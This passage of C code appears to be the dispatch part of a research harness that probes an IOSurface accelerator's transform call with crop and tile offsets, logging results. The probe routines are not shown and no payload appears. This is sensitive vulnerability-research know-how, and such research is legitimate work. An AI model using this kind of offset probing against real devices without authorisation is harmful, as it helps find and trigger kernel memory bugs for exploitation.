    IOSurfaceRef dst = make_surface(32, 32, 'BGRA', 32 * 32 * 4, nil, nil);
    if (!src || !dst) {
        log_both("base surface create fail src=%p dst=%p", src, dst);
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        return -1;
    }

    if (full == 0) {
        IOReturn safe = kIOReturnError;
        for (int attempt = 0; attempt < 5; attempt++) {
            uint32_t cmd = 0;
            safe = call_transform_safe(acc, src, dst, &cmd);
            log_case("safe", "u32_8", 0, 0, 0, 0, safe, cmd);
            if (safe == kIOReturnSuccess) break;
            usleep(300000);
        }
        CFRelease(src);
        CFRelease(dst);
        return (safe == kIOReturnSuccess) ? 0 : -1;
    }

    if (full == 1) {
        fprintf(stderr, "[*] starting targeted CGRect probe\n");
        probe_crop_cgrect_targeted(acc, src, dst);
        CFRelease(src);
        CFRelease(dst);
        fprintf(stderr, "[*] targeted done\n");
        return 0;
    }

    if (full == 3) {
        fprintf(stderr, "[*] starting targeted tile probe\n");
        probe_tile_targeted(acc, src);
        CFRelease(src);
        CFRelease(dst);
        fprintf(stderr, "[*] tile targeted done\n");
        return 0;
    }

    if (full == 4) {
        fprintf(stderr, "[*] starting crop 0x100000 probe\n");
        probe_crop_100000(acc, src, dst);
        CFRelease(src);
        CFRelease(dst);
        fprintf(stderr, "[*] crop 0x100000 done\n");
        return 0;
    }

    fprintf(stderr, "[*] starting crop-offset probe\n");
    probe_crop_offsets(acc, src, dst);

    fprintf(stderr, "[*] starting tile-offset probe\n");
    probe_tile_offsets(acc, src);

    CFRelease(src);
    CFRelease(dst);
    fprintf(stderr, "[*] done\n");
    return 0;
}
